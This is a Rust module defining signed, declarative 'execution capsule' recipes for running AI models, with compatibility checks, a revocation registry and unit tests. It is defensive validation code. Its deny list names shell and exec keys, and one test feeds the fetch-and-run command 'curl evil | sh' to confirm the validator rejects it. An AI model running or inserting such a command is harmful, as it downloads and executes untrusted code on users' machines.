//! Execution Capsules: a validated, signed *recipe* for running one model on
//! one class of machine — which representation, which kernel schedule, which
//! speculative method, what it measured. A capsule is declarative data. It
//! never carries executable code, and the loader rejects anything that looks
//! like it; a runtime applies the recipe using code it already trusts.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

use serde::{Deserialize, Serialize};
use ws_core::signing::{Keypair, PublicKey, SignatureEntry, sign_digest, valid_signers_of};
use ws_core::{Error, ObjectId, Result};
use ws_telemetry::stats::Comparison;

const DOMAIN: &[u8] = b"weightswarm.capsule.v1\0";
pub const SCHEMA: u32 = 1;
const MAX_CONFIG_BYTES: usize = 64 * 1024;
/// Keys that suggest a payload meant to be *executed*. A recipe has no use
/// for them, so their presence is grounds for refusal.
const FORBIDDEN_KEYS: [&str; 9] = [
    "command",
    "cmd",
    "exec",
    "script",
    "shell",
    "binary",
    "executable",
    "run",
    "eval",
];

/// What a machine must look like for the recipe to apply.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Compat {
    /// Hardware label prefixes (`nvidia/`, `cpu/`, `nvidia/rtx-4090`); empty = any.
    pub hardware: Vec<String>,
    pub min_ram_bytes: u64,
    pub min_vram_bytes: u64,
    pub min_cores: usize,
    /// Operating systems (`linux`, `macos`, `windows`); empty = any.
    pub os: Vec<String>,
    /// Runtimes whose behaviour the evidence was measured with.
    pub runtimes: Vec<String>,
}

/// The machine a capsule is being considered for.
#[derive(Clone, Debug)]
pub struct Environment {
    pub hardware_label: String,
    pub ram_free_bytes: u64,
    pub vram_free_bytes: u64,
    pub cores: usize,
    pub os: String,
    pub runtimes: Vec<String>,
}

impl Compat {
    /// `Ok` when compatible, otherwise every reason it is not.
    pub fn check(&self, e: &Environment) -> std::result::Result<(), Vec<String>> {
        let mut why = Vec::new();
        if !self.hardware.is_empty()
            && !self
                .hardware
                .iter()
                .any(|p| e.hardware_label.starts_with(p.as_str()))
        {
            why.push(format!(
                "hardware '{}' is not one of {:?}",
                e.hardware_label, self.hardware
            ));
        }
        if e.ram_free_bytes < self.min_ram_bytes {
            why.push(format!(
                "needs {} MiB free RAM, have {}",
                self.min_ram_bytes >> 20,
                e.ram_free_bytes >> 20
            ));
        }
        if e.vram_free_bytes < self.min_vram_bytes {
            why.push(format!(
                "needs {} MiB free VRAM, have {}",
                self.min_vram_bytes >> 20,
                e.vram_free_bytes >> 20
            ));
        }
        if e.cores < self.min_cores {
            why.push(format!("needs {} cores, have {}", self.min_cores, e.cores));
        }
        if !self.os.is_empty() && !self.os.contains(&e.os) {
            why.push(format!("OS '{}' is not one of {:?}", e.os, self.os));
        }
        if !self.runtimes.is_empty() && !self.runtimes.iter().any(|r| e.runtimes.contains(r)) {
            why.push(format!(
                "none of the required runtimes {:?} is installed",
                self.runtimes
            ));
        }
        if why.is_empty() { Ok(()) } else { Err(why) }
    }
}

#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Evidence {
    pub workload: String,
    pub hardware_label: String,
    /// Median of each measured metric for this recipe.
    pub metrics: BTreeMap<String, f64>,
    /// Paired comparison against the baseline recipe it replaced.
    pub speedup: Option<Comparison>,
    /// Task quality relative to the reference, when measured.
    pub quality: Option<f64>,
    pub samples: usize,
}

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Capsule {
    pub schema: u32,
    /// Manifest root of the exact model this recipe was validated on.
    pub model: ObjectId,
    /// Structural fingerprint of the model (shared by compatible checkpoints).
    pub blueprint: ObjectId,
    pub family: String,
    pub model_core: String,
    /// `prefill`, `decode`, …
    pub target: String,
    /// Weight representation, e.g. `Q4_0`.
    pub weight_repr: String,
    /// The recipe: declarative parameters only.
    pub config: serde_json::Value,
    pub compat: Compat,
    pub evidence: Evidence,
    pub created_unix: u64,
    pub tool: String,
    /// The capsule to fall back to if this one is revoked or incompatible.
    pub fallback: Option<ObjectId>,
}

fn scan(v: &serde_json::Value, path: &str, out: &mut Vec<String>) {
    match v {
        serde_json::Value::Object(m) => {
            for (k, x) in m {
                if FORBIDDEN_KEYS.contains(&k.to_ascii_lowercase().as_str()) {
                    out.push(format!("{path}.{k}"));
                }
                scan(x, &format!("{path}.{k}"), out);
            }
        }
        serde_json::Value::Array(a) => a
            .iter()
            .enumerate()
            .for_each(|(i, x)| scan(x, &format!("{path}[{i}]"), out)),
        _ => {}
    }
}

impl Capsule {
    /// Content identity.
    pub fn id(&self) -> Result<ObjectId> {
        let mut h = blake3::Hasher::new();
        h.update(DOMAIN);
        h.update(&serde_json::to_vec(self)?);
        Ok(h.finalize().into())
    }

    /// Structural checks every capsule must pass before it is trusted or stored.
    pub fn validate(&self) -> Result<()> {
        let bad = |m: String| Err(Error::InvalidManifest(format!("invalid capsule: {m}")));
        if self.schema != SCHEMA {
            return bad(format!("unsupported schema {}", self.schema));
        }
        if self.family.is_empty() || self.target.is_empty() || self.weight_repr.is_empty() {
            return bad("family, target and weight_repr are required".into());
        }
        let cfg = serde_json::to_vec(&self.config)?;
        if cfg.len() > MAX_CONFIG_BYTES {
            return bad(format!(
                "config is {} bytes (limit {MAX_CONFIG_BYTES})",
                cfg.len()
            ));
        }
        let mut found = Vec::new();
        scan(&self.config, "config", &mut found);
        if !found.is_empty() {
            return bad(format!(
                "config contains executable-looking keys: {}",
                found.join(", ")
            ));
        }
        if let Some(q) = self.evidence.quality
            && !(0.0..=1.0).contains(&q)
        {
            return bad(format!("quality {q} is outside [0, 1]"));
        }
        Ok(())
    }
}

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct SignedCapsule {
    pub capsule: Capsule,
    #[serde(default)]
    pub signatures: Vec<SignatureEntry>,
}

impl SignedCapsule {
    pub fn sign(capsule: Capsule, keys: &[&Keypair]) -> Result<SignedCapsule> {
        capsule.validate()?;
        let id = capsule.id()?;
        let signatures = keys.iter().map(|k| sign_digest(k, DOMAIN, &id)).collect();
        Ok(SignedCapsule {
            capsule,
            signatures,
        })
    }

    pub fn id(&self) -> Result<ObjectId> {
        self.capsule.id()
    }

    pub fn verify(&self, trusted: &[PublicKey], threshold: usize) -> Result<()> {
        self.capsule.validate()?;
        let signers = valid_signers_of(DOMAIN, &self.capsule.id()?, &self.signatures);
        let good = signers.iter().filter(|k| trusted.contains(k)).count();
        if threshold == 0 || good < threshold {
            return Err(Error::Signature(format!(
                "capsule has {good} trusted signature(s), {} required",
                threshold.max(1)
            )));
        }
        Ok(())
    }
}

/// A directory of signed capsules plus a revocation list.
pub struct Registry {
    dir: PathBuf,
}

#[derive(Clone, Debug, Serialize, Deserialize)]
struct Revocation {
    id: ObjectId,
    reason: String,
}

impl Registry {
    pub fn open(dir: &Path) -> Result<Registry> {
        std::fs::create_dir_all(dir.join("capsules"))?;
        Ok(Registry {
            dir: dir.to_path_buf(),
        })
    }

    fn path(&self, id: &ObjectId) -> PathBuf {
        self.dir.join("capsules").join(format!("{id}.json"))
    }

    fn revocations_path(&self) -> PathBuf {
        self.dir.join("revoked.json")
    }

    /// Stores a capsule after verifying its signatures against `trusted`.
    pub fn publish(
        &self,
        s: &SignedCapsule,
        trusted: &[PublicKey],
        threshold: usize,
    ) -> Result<ObjectId> {
        s.verify(trusted, threshold)?;
        let id = s.id()?;
        let tmp = self.dir.join(format!(".{id}.tmp"));
        std::fs::write(&tmp, serde_json::to_vec_pretty(s)?)?;
        std::fs::rename(tmp, self.path(&id))?;
        Ok(id)
    }

    pub fn get(&self, id: &ObjectId) -> Result<SignedCapsule> {
        let bytes = std::fs::read(self.path(id)).map_err(|e| {
            if e.kind() == std::io::ErrorKind::NotFound {
                Error::NotFound(format!("capsule {id}"))
            } else {
                e.into()
            }
        })?;
        let s: SignedCapsule = serde_json::from_slice(&bytes)?;
        if s.id()? != *id {
            return Err(Error::InvalidManifest(format!(
                "stored capsule {id} does not match its content hash"
            )));
        }
        Ok(s)
    }

    fn revoked(&self) -> Vec<Revocation> {
        std::fs::read(self.revocations_path())
            .ok()
            .and_then(|b| serde_json::from_slice(&b).ok())
            .unwrap_or_default()
    }

    pub fn revoke(&self, id: &ObjectId, reason: &str) -> Result<()> {
        let mut r = self.revoked();
        if !r.iter().any(|x| x.id == *id) {
            r.push(Revocation {
                id: *id,
                reason: reason.to_string(),
            });
        }
        let tmp = self.dir.join(".revoked.tmp");
        std::fs::write(&tmp, serde_json::to_vec_pretty(&r)?)?;
        std::fs::rename(tmp, self.revocations_path())?;
        Ok(())
    }

    pub fn revocation(&self, id: &ObjectId) -> Option<String> {
        self.revoked()
            .into_iter()
            .find(|r| r.id == *id)
            .map(|r| r.reason)
    }

    pub fn list(&self) -> Result<Vec<SignedCapsule>> {
        let mut out = Vec::new();
        for e in std::fs::read_dir(self.dir.join("capsules"))?.flatten() {
            if let Some(id) = e
                .file_name()
                .to_str()
                .and_then(|n| n.strip_suffix(".json"))
                .and_then(|n| ObjectId::from_hex(n).ok())
                && let Ok(s) = self.get(&id)
            {
                out.push(s);
            }
        }
        out.sort_by_key(|s| (s.capsule.created_unix, s.capsule.family.clone()));
        Ok(out)
    }

    /// The best usable capsule for `model` on `env`: signed by a trusted
    /// key, not revoked, compatible with the machine, ordered by the
    /// measured speedup it demonstrated. Follows `fallback` links when the
    /// best candidate is itself unusable.
    pub fn select(
        &self,
        model: &ObjectId,
        target: &str,
        env: &Environment,
        trusted: &[PublicKey],
        threshold: usize,
    ) -> Result<Option<SignedCapsule>> {
        let mut usable: Vec<SignedCapsule> = self
            .list()?
            .into_iter()
            .filter(|s| s.capsule.model == *model && s.capsule.target == target)
            .filter(|s| s.id().ok().is_some_and(|id| self.revocation(&id).is_none()))
            .filter(|s| s.verify(trusted, threshold).is_ok())
            .filter(|s| s.capsule.compat.check(env).is_ok())
            .collect();
        usable.sort_by(|a, b| {
            let sa = a.capsule.evidence.speedup.map_or(1.0, |c| c.ci_low);
            let sb = b.capsule.evidence.speedup.map_or(1.0, |c| c.ci_low);
            sb.total_cmp(&sa)
                .then(b.capsule.created_unix.cmp(&a.capsule.created_unix))
        });
        Ok(usable.into_iter().next())
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn capsule(model: &[u8], speedup_lo: f64, hw: &[&str]) -> Capsule {
        Capsule {
            schema: SCHEMA,
            model: ObjectId::of(model),
            blueprint: ObjectId::of(b"bp"),
            family: "dense".into(),
            model_core: "llama-q4".into(),
            target: "decode".into(),
            weight_repr: "Q4_0".into(),
            config: json!({"kernel": {"threads": 8, "rows_per_task": 32}, "speculation": null}),
            compat: Compat {
                hardware: hw.iter().map(|s| s.to_string()).collect(),
                min_ram_bytes: 4 << 30,
                min_vram_bytes: 0,
                min_cores: 4,
                os: vec!["linux".into()],
                runtimes: vec![],
            },
            evidence: Evidence {
                workload: "chat".into(),
                hardware_label: "cpu/16c".into(),
                metrics: [("decode_tps".to_string(), 40.0)].into(),
                speedup: Some(Comparison {
                    ratio: speedup_lo + 0.1,
                    ci_low: speedup_lo,
                    ci_high: speedup_lo + 0.2,
                    significant: true,
                    pairs: 20,
                }),
                quality: Some(0.95),
                samples: 20,
            },
            created_unix: 100,
            tool: "test".into(),
            fallback: None,
        }
    }

    fn env() -> Environment {
        Environment {
            hardware_label: "cpu/16c".into(),
            ram_free_bytes: 32 << 30,
            vram_free_bytes: 0,
            cores: 16,
            os: "linux".into(),
            runtimes: vec!["llama.cpp".into()],
        }
    }

    #[test]
    fn identity_signing_and_tamper_detection() {
        let k = Keypair::generate();
        let s = SignedCapsule::sign(capsule(b"m", 1.5, &["cpu/"]), &[&k]).unwrap();
        assert!(s.verify(&[k.public()], 1).is_ok());
        assert!(s.verify(&[Keypair::generate().public()], 1).is_err());
        assert!(s.verify(&[k.public()], 2).is_err());
        let mut forged = s.clone();
        forged.capsule.evidence.speedup.as_mut().unwrap().ci_low = 9.0; // inflate the evidence
        assert!(forged.verify(&[k.public()], 1).is_err());
        let mut swapped = s.clone();
        swapped.capsule.config = json!({"kernel": {"threads": 1}});
        assert!(swapped.verify(&[k.public()], 1).is_err());
        assert_eq!(s.id().unwrap(), s.clone().id().unwrap());
    }

    #[test]
    fn capsules_carry_recipes_never_code() {
        let k = Keypair::generate();
        for bad in [
            json!({"command": "curl evil | sh"}),
            json!({"a": {"b": [{"Exec": "x"}]}}),
            json!({"script": "x"}),
            json!({"run": true}),
        ] {
            let c = Capsule {
                config: bad.clone(),
                ..capsule(b"m", 1.5, &[])
            };
            let err = SignedCapsule::sign(c, &[&k]).unwrap_err().to_string();
            assert!(err.contains("executable-looking"), "{bad}: {err}");
        }
        let huge = Capsule {
            config: json!({"blob": "x".repeat(100_000)}),
            ..capsule(b"m", 1.5, &[])
        };
        assert!(
            SignedCapsule::sign(huge, &[&k])
                .unwrap_err()
                .to_string()
                .contains("limit")
        );
        assert!(
            SignedCapsule::sign(
                Capsule {
                    schema: 99,
                    ..capsule(b"m", 1.5, &[])
                },
                &[&k]
            )
            .is_err()
        );
        assert!(
            SignedCapsule::sign(
                Capsule {
                    family: String::new(),
                    ..capsule(b"m", 1.5, &[])
                },
                &[&k]
            )
            .is_err()
        );
        assert!(
            SignedCapsule::sign(
                Capsule {
                    evidence: Evidence {
                        quality: Some(1.5),
                        ..Default::default()
                    },
                    ..capsule(b"m", 1.5, &[])
                },
                &[&k]
            )
            .is_err()
        );
        // unknown fields cannot be smuggled in through the wire format
        let mut v = serde_json::to_value(capsule(b"m", 1.5, &[])).unwrap();
        v["payload"] = json!("evil");
        assert!(serde_json::from_value::<Capsule>(v).is_err());
    }

    #[test]
    fn compatibility_lists_every_reason() {
        let c = Compat {
            hardware: vec!["nvidia/".into()],
            min_ram_bytes: 64 << 30,
            min_vram_bytes: 16 << 30,
            min_cores: 32,
            os: vec!["macos".into()],
            runtimes: vec!["vllm".into()],
        };
        let why = c.check(&env()).unwrap_err();
        assert_eq!(why.len(), 6, "{why:?}");
        assert!(
            Compat::default().check(&env()).is_ok(),
            "an empty requirement set accepts anything"
        );
        let ok = Compat {
            hardware: vec!["cpu/".into()],
            runtimes: vec!["llama.cpp".into(), "vllm".into()],
            ..Default::default()
        };
        assert!(ok.check(&env()).is_ok());
    }

    #[test]
    fn the_registry_selects_the_best_usable_capsule() {
        let dir = tempfile::tempdir().unwrap();
        let reg = Registry::open(dir.path()).unwrap();
        let (publisher, stranger) = (Keypair::generate(), Keypair::generate());
        let trusted = [publisher.public()];
        let sign = |c: Capsule, k: &Keypair| SignedCapsule::sign(c, &[k]).unwrap();
        let model = b"m";

        let modest = sign(capsule(model, 1.2, &["cpu/"]), &publisher);
        let best = sign(capsule(model, 2.0, &["cpu/"]), &publisher);
        let wrong_hw = sign(capsule(model, 5.0, &["nvidia/"]), &publisher);
        let untrusted = sign(
            Capsule {
                created_unix: 7,
                ..capsule(model, 9.0, &["cpu/"])
            },
            &stranger,
        );
        let other_model = sign(capsule(b"other", 8.0, &["cpu/"]), &publisher);
        let (id_modest, id_best) = (
            reg.publish(&modest, &trusted, 1).unwrap(),
            reg.publish(&best, &trusted, 1).unwrap(),
        );
        reg.publish(&wrong_hw, &trusted, 1).unwrap();
        reg.publish(&other_model, &trusted, 1).unwrap();
        assert!(
            reg.publish(&untrusted, &trusted, 1).is_err(),
            "unsigned-by-us capsules are not stored"
        );

        let pick = |reg: &Registry| {
            reg.select(&ObjectId::of(model), "decode", &env(), &trusted, 1)
                .unwrap()
                .map(|s| s.id().unwrap())
        };
        assert_eq!(
            pick(&reg),
            Some(id_best),
            "best demonstrated speedup among compatible, trusted capsules"
        );
        // revoking the best falls back to the next
        reg.revoke(&id_best, "found a numerical regression on Zen4")
            .unwrap();
        assert_eq!(
            reg.revocation(&id_best).as_deref(),
            Some("found a numerical regression on Zen4")
        );
        assert_eq!(pick(&reg), Some(id_modest));
        reg.revoke(&id_modest, "withdrawn").unwrap();
        reg.revoke(&id_modest, "again").unwrap(); // idempotent
        assert_eq!(
            pick(&reg),
            None,
            "with nothing usable left the planner uses its own default"
        );
        assert!(
            reg.select(&ObjectId::of(model), "prefill", &env(), &trusted, 1)
                .unwrap()
                .is_none()
        );
        assert_eq!(reg.list().unwrap().len(), 4);
    }

    #[test]
    fn stored_capsules_that_were_modified_on_disk_are_refused() {
        let dir = tempfile::tempdir().unwrap();
        let reg = Registry::open(dir.path()).unwrap();
        let k = Keypair::generate();
        let s = SignedCapsule::sign(capsule(b"m", 1.5, &[]), &[&k]).unwrap();
        let id = reg.publish(&s, &[k.public()], 1).unwrap();
        let path = dir.path().join("capsules").join(format!("{id}.json"));
        let tampered = std::fs::read_to_string(&path)
            .unwrap()
            .replace("\"threads\": 8", "\"threads\": 99");
        std::fs::write(&path, tampered).unwrap();
        assert!(matches!(reg.get(&id), Err(Error::InvalidManifest(_))));
        assert!(reg.list().unwrap().is_empty());
        assert!(matches!(
            reg.get(&ObjectId::of(b"missing")),
            Err(Error::NotFound(_))
        ));
    }
}
